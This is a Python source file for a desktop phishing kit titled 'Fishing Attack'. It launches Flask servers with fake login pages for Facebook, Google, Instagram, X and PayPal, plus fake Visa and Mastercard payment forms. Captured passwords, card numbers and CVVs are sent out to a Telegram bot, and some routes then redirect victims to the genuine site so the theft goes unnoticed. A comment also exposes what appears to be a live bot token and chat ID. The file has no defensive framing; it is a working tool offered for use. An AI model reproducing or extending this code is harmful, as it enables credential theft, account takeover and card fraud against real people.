from customtkinter import CTk, CTkLabel, CTkButton, set_appearance_mode, set_default_color_theme, CTkEntry
import webbrowser
import requests
from tkinter import messagebox
from flask import Flask, render_template, request, redirect, url_for, jsonify, abort
from PIL import Image, ImageTk
import threading
import time
import os
import socket

class PhishingServer:
    @staticmethod
    def check_template_exists(template_name):
        """Check if template file exists in templates directory"""
        template_path = os.path.join('templates', template_name)
        return os.path.exists(template_path)

    @staticmethod
    def is_port_in_use(port):
        """Check if port is already in use"""
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            return s.connect_ex(('localhost', port)) == 0

    @staticmethod
    def log_credentials(data, token=None, chat_id=None):
        """Send credentials via Telegram or print to console"""
        message = f"🎣 {data.get('platform', 'Unknown')} Credentials 🎣\n\n"
        for key, value in data.items():
            if key != 'platform':
                message += f"🔑 {key.capitalize()}: {value}\n"
        
        print("\n" + "="*50)
        print(message)
        print("="*50 + "\n")
        
        if token and chat_id:
            try:
                url = f"https://api.telegram.org/bot{token}/sendMessage"
                payload = {
                    'chat_id': chat_id,
                    'text': message
                }
                response = requests.post(url, data=payload)
                if response.status_code != 200:
                    print(f"Failed to send Telegram message. Status code: {response.status_code}")
            except Exception as e:
                print(f"Telegram send error: {str(e)}")

    @staticmethod
    def facebook(token=None, chat_id=None):
        """Facebook phishing server"""
        port = 5000
        if PhishingServer.is_port_in_use(port):
            print(f"Facebook server couldn't start. Port {port} is in use!")
            return

        app = Flask(__name__)
        
        @app.route('/', methods=['GET'])
        def home():
            if not PhishingServer.check_template_exists('facebook.html'):
                abort(404, description="Facebook template not found")
            return render_template('facebook.html')
        
        @app.route('/login', methods=['POST'])
        def login():
            credentials = {
                'email': request.form.get('email'),
                'password': request.form.get('password'),
                'platform': 'Facebook'
            }
            PhishingServer.log_credentials(credentials, token, chat_id)
            return redirect(url_for('home'))
        
        app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

    @staticmethod
    def google(token=None, chat_id=None):
        """Google phishing server"""
        port = 5001
        if PhishingServer.is_port_in_use(port):
            print(f"Google server couldn't start. Port {port} is in use!")
            return

        app = Flask(__name__)
        
        @app.route('/')
        def index():
            if not PhishingServer.check_template_exists('login_mail.html'):
                abort(404, description="Google mail template not found")
            return render_template('login_mail.html')
        
        @app.route('/login_pass')
        def login_pass():
            email = request.args.get('email')
            if not email:
                return redirect(url_for('index'))
            if not PhishingServer.check_template_exists('login_pass.html'):
                abort(404, description="Google password template not found")
            return render_template('login_pass.html', email=email)
        
        @app.route('/login', methods=['POST'])
        def login():
            credentials = {
                'email': request.form.get('email'),
                'password': request.form.get('password'),
                'platform': 'Google'
            }
            PhishingServer.log_credentials(credentials, token, chat_id)
            return redirect('https://myaccount.google.com/')
        
        app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

    @staticmethod
    def instagram(token=None, chat_id=None):
        """Instagram phishing server"""
        port = 5002
        if PhishingServer.is_port_in_use(port):
            print(f"Instagram server couldn't start. Port {port} is in use!")
            return

        app = Flask(__name__)
        
        @app.route('/', methods=['GET'])
        def home():
            if not PhishingServer.check_template_exists('instagram.html'):
                abort(404, description="Instagram template not found")
            return render_template('instagram.html')
        
        @app.route('/login', methods=['POST'])
        def login():
            credentials = {
                'username': request.form.get('username'),
                'password': request.form.get('password'),
                'platform': 'Instagram'
            }
            PhishingServer.log_credentials(credentials, token, chat_id)
            return redirect(url_for('home'))
        
        app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

    @staticmethod
    def visa(token=None, chat_id=None):
        """Visa phishing server"""
        port = 5003
        if PhishingServer.is_port_in_use(port):
            print(f"Visa server couldn't start. Port {port} is in use!")
            return

        app = Flask(__name__)
        
        @app.route('/', methods=['GET'])
        def home():
            if not PhishingServer.check_template_exists('visa.html'):
                abort(404, description="Visa template not found")
            return render_template('visa.html')
        
        @app.route('/process_payment', methods=['POST'])
        def process_payment():
            payment_data = {
                'card_name': request.json.get('card_name'),
                'card_number': request.json.get('card_number'),
                'expiry': request.json.get('expiry'),
                'cvv': request.json.get('cvv'),
                'platform': 'Visa'
            }
            PhishingServer.log_credentials(payment_data, token, chat_id)
            return jsonify({"status": "success", "message": "Payment processed"})
        
        app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

    @staticmethod
    def x(token=None, chat_id=None):
        """X (Twitter) phishing server"""
        port = 5004
        if PhishingServer.is_port_in_use(port):
            print(f"X server couldn't start. Port {port} is in use!")
            return

        app = Flask(__name__)
        
        @app.route('/', methods=['GET'])
        def home():
            if not PhishingServer.check_template_exists('x.html'):
                abort(404, description="X template not found")
            return render_template('x.html')
        
        @app.route('/login', methods=['POST'])
        def login():
            try:
                username = request.form.get('username', '').strip()
                password = request.form.get('password', '').strip()
                
                credentials = {
                    'username': username,
                    'password': password,
                    'platform': 'X (Twitter)'
                }
                PhishingServer.log_credentials(credentials, token, chat_id)
                return redirect(url_for('home'))
            except Exception as e:
                print(f"X login error: {str(e)}")
                return redirect(url_for('home'))

        app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False) # 7975035019:AAEZlcaReNPBBhuOj1mGOW0aO1oT9pIQ7lA 743500292

    @staticmethod
    def paypal(token=None, chat_id=None):
        """PayPal phishing server"""
        port = 5005
        if PhishingServer.is_port_in_use(port):
            print(f"PayPal server couldn't start. Port {port} is in use!")
            return

        app = Flask(__name__)
        
        @app.route('/', methods=['GET'])
        def home():
            if not PhishingServer.check_template_exists('paypal.html'):
                abort(404, description="PayPal template not found")
            return render_template('paypal.html')
        
        @app.route('/login', methods=['POST'])
        def login():
            try:
                username = request.form.get('username', '').strip()
                password = request.form.get('password', '').strip()
                
                credentials = {
                    'username': username,
                    'password': password,
                    'platform': 'PayPal'
                }
                PhishingServer.log_credentials(credentials, token, chat_id)
                
                # إعادة توجيه إلى صفحة PayPal الحقيقية بعد جمع البيانات
                return redirect('https://www.paypal.com', code=302)
            except Exception as e:
                print(f"PayPal login error: {str(e)}")
                return redirect(url_for('home'))

        app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

    @staticmethod
    def mastrcard(token=None, chat_id=None):
        """mastrcard phishing server"""
        port = 5006
        if PhishingServer.is_port_in_use(port):
            print(f"mastrcard server couldn't start. Port {port} is in use!")
            return

        app = Flask(__name__)
        
        @app.route('/', methods=['GET'])
        def home():
            if not PhishingServer.check_template_exists('mastr.html'):
                abort(404, description="mastrcard template not found")
            return render_template('mastr.html')
        
        @app.route('/login', methods=['POST'])
        def login():
            try:
                username = request.form.get('username', '').strip()
                password = request.form.get('password', '').strip()
                
                credentials = {
                    'username': username,
                    'password': password,
                    'platform': 'mastrcard'
                }
                PhishingServer.log_credentials(credentials, token, chat_id)
                
                # إعادة توجيه إلى صفحة mastrcard الحقيقية بعد جمع البيانات
                return render_template('mastrcard.html')
            except Exception as e:
                print(f"mastrcard login error: {str(e)}")
                return redirect(url_for('home'))

        app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

class App(CTk):
    def __init__(self):
        super().__init__()
        self.load_images()
        self.__background_image__()
        self.__entrys__()
        self.__buttons__()
        self.__settings__()

    def contact_us(self):
        webbrowser.open('https://t.me/lw_w7')

    def load_images(self):
        """Load all button images"""
        self.button_images = {
            'facebook': {
                'normal': ImageTk.PhotoImage(Image.open('src/facebook.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/facebook press.png'))
            },
            'instagram': {
                'normal': ImageTk.PhotoImage(Image.open('src/instagram.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/instagram press.png'))
            },
            'x': {
                'normal': ImageTk.PhotoImage(Image.open('src/x.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/x press.png'))
            },
            'google': {
                'normal': ImageTk.PhotoImage(Image.open('src/google.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/google press.png'))
            },
            'visa': {
                'normal': ImageTk.PhotoImage(Image.open('src/visa.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/visa press.png'))},
            'master': {
                'normal': ImageTk.PhotoImage(Image.open('src/master.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/master press.png'))},
            'paypal': {
                'normal': ImageTk.PhotoImage(Image.open('src/paypal.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/paypal press.png'))
            },
            'contact': {
                'normal': ImageTk.PhotoImage(Image.open('src/contact.png')),
                'pressed': ImageTk.PhotoImage(Image.open('src/contact press.png'))
            }
        }

    def __buttons__(self):
        """Create and place all buttons"""
        button_config = {
            'text': '',
            'hover_color': '#262626',
            'fg_color': '#262626',
            'bg_color': '#262626'
        }

        # Facebook Button
        self.facebook_button = CTkButton(self,
            image=self.button_images['facebook']['normal'],
            command=lambda: self.start_server('facebook'),
            **button_config)
        self.facebook_button.place(x=363, y=275)
        self.facebook_button.bind('<Button-1>', lambda e: self.change_button_image('facebook', 'pressed'))
        self.facebook_button.bind('<ButtonRelease>', lambda e: self.change_button_image('facebook', 'normal'))

        # Instagram Button
        self.instagram_button = CTkButton(self,
            image=self.button_images['instagram']['normal'],
            command=lambda: self.start_server('instagram'),
            **button_config)
        self.instagram_button.place(x=493, y=275)
        self.instagram_button.bind('<Button-1>', lambda e: self.change_button_image('instagram', 'pressed'))
        self.instagram_button.bind('<ButtonRelease>', lambda e: self.change_button_image('instagram', 'normal'))

        # X Button
        self.x_button = CTkButton(self,
            image=self.button_images['x']['normal'],
            command=lambda: self.start_server('x'),
            **button_config)
        self.x_button.place(x=103, y=433)
        self.x_button.bind('<Button-1>', lambda e: self.change_button_image('x', 'pressed'))
        self.x_button.bind('<ButtonRelease>', lambda e: self.change_button_image('x', 'normal'))

        # Google Button
        self.google_button = CTkButton(self,
            image=self.button_images['google']['normal'],
            command=lambda: self.start_server('google'),
            **button_config)
        self.google_button.place(x=363, y=433)
        self.google_button.bind('<Button-1>', lambda e: self.change_button_image('google', 'pressed'))
        self.google_button.bind('<ButtonRelease>', lambda e: self.change_button_image('google', 'normal'))

        # Visa Button
        self.visa_button = CTkButton(self,
            image=self.button_images['visa']['normal'],
            command=lambda: self.start_server('visa'),
            **button_config)
        self.visa_button.place(x=233, y=433)
        self.visa_button.bind('<Button-1>', lambda e: self.change_button_image('visa', 'pressed'))
        self.visa_button.bind('<ButtonRelease>', lambda e: self.change_button_image('visa', 'normal'))

        # PayPal Button
        self.paypal_button = CTkButton(self,
            image=self.button_images['paypal']['normal'],
            command=lambda: self.start_server('paypal'),
            **button_config)
        self.paypal_button.place(x=233, y=277)
        self.paypal_button.bind('<Button-1>', lambda e: self.change_button_image('paypal', 'pressed'))
        self.paypal_button.bind('<ButtonRelease>', lambda e: self.change_button_image('paypal', 'normal'))

        # Mastrcard Button
        self.master_button = CTkButton(self,
            image=self.button_images['master']['normal'],
            command=lambda: self.start_server('mastrcard'),
            **button_config)
        self.master_button.place(x=103, y=275)
        self.master_button.bind('<Button-1>', lambda e: self.change_button_image('master', 'pressed'))
        self.master_button.bind('<ButtonRelease>', lambda e: self.change_button_image('master', 'normal'))

        # Contact Button
        self.contact_button = CTkButton(self,
            image=self.button_images['contact']['normal'],
            command=self.contact_us,
            **button_config)
        self.contact_button.place(x=493, y=433)
        self.contact_button.bind('<Button-1>', lambda e: self.change_button_image('contact', 'pressed'))
        self.contact_button.bind('<ButtonRelease>', lambda e: self.change_button_image('contact', 'normal'))

    def start_server(self, platform):
        """Start the selected phishing server"""
        if len(self.token.get()) > 5 and len(self.id.get()) > 0:
            port_mapping = {
                'facebook': 5000,
                'google': 5001,
                'instagram': 5002,
                'visa': 5003,
                'x': 5004,
                'paypal': 5005,
                'mastrcard': 5006
            }
            
            # Stop any running server on this port
            if hasattr(self, f'{platform}_server_thread'):
                old_thread = getattr(self, f'{platform}_server_thread')
                if old_thread.is_alive():
                    return

            # Create thread with token and chat_id
            def run_server():
                server_func = getattr(PhishingServer, platform)
                server_func(token=self.token.get(), chat_id=self.id.get())

            server_thread = threading.Thread(
                target=run_server,
                name=f'{platform}_server',
                daemon=True
            )
            server_thread.start()
            setattr(self, f'{platform}_server_thread', server_thread)
            
            time.sleep(1)  # Wait for server to start
            webbrowser.open(f'http://localhost:{port_mapping[platform]}')
        else:
            messagebox.showerror('Error', 'You must enter both Bot Token and Chat ID')

    def change_button_image(self, button_name, state):
        """Change button image based on state (pressed/normal)"""
        button = getattr(self, f"{button_name}_button")
        button.configure(image=self.button_images[button_name][state])

    def __entrys__(self):
        """Create token and ID entry fields
           This application was programmed by the programmer Muhammad Hamza, my account on Telegram: @lw_w7 """
        self.token = CTkEntry(self,
            corner_radius=100,
            placeholder_text='Bot Token',
            placeholder_text_color='silver',
            fg_color='#323232',
            bg_color='#262626',
            text_color='white',
            width=206,
            justify='center')
        
        self.id = CTkEntry(self,
            corner_radius=100,
            placeholder_text='Chat ID',
            placeholder_text_color='silver',
            fg_color='#323232',
            bg_color='#262626',
            text_color='white',
            width=206,
            justify='center')
        
        self.token.place(x=114, y=225)
        self.id.place(x=414, y=225)

    def __background_image__(self):
        """Load and display background image"""
        img = Image.open('src/body.png')
        img = ImageTk.PhotoImage(img)
        CTkLabel(self,
            image=img,
            text='',
            fg_color='#262626',
            bg_color='#262626'
        ).pack(pady=11)

    def __settings__(self):
        """Configure main window settings"""
        self.title("Fishing Attack")
        #  self.iconbitmap('src/icon.ico')
        self.geometry("750x600")
        self.resizable(False, False)
        self.config(background='#262626')
        set_appearance_mode("dark")
        set_default_color_theme("blue")
        self.mainloop()

if __name__ == '__main__':
    App()
